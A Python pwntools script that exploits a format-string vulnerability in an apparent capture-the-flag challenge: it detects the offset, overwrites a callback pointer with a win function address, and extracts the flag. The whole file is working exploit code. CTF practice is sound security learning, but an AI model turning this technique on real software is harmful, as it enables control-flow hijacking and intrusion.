
from pwn import *
import re

context.arch = "amd64"
context.log_level = "info"

HOST = "chall.nusahack.id"
PORT = 34336

WIN = 0x401216
TARGET = 0x404068

# Connect to remote challenge
p = remote(HOST, PORT)

p.recvuntil(b"Lo: ", timeout=5)

# Detect format string offset
def exec_fmt(payload):
    p.sendline(payload)
    return p.recvuntil(b"Lo: ", timeout=5)

fmt = FmtStr(exec_fmt)
offset = fmt.offset

log.success(f"Format string offset: {offset}")

# Overwrite callback pointer
payload = fmtstr_payload(
    offset,
    {TARGET: WIN},
    write_size="short"
)

log.info(f"Payload length: {len(payload)}")

# Trigger exploit
p.sendline(payload)

# Receive flag
output = p.recvall(timeout=5).decode(errors="replace")
print(output)

# Extract HF10 flag
match = re.search(r"HF10\{[^}\r\n]+\}", output)

if match:
    log.success(f"FLAG: {match.group(0)}")
else:
    log.warning("Flag HF10{...} tidak ditemukan.")
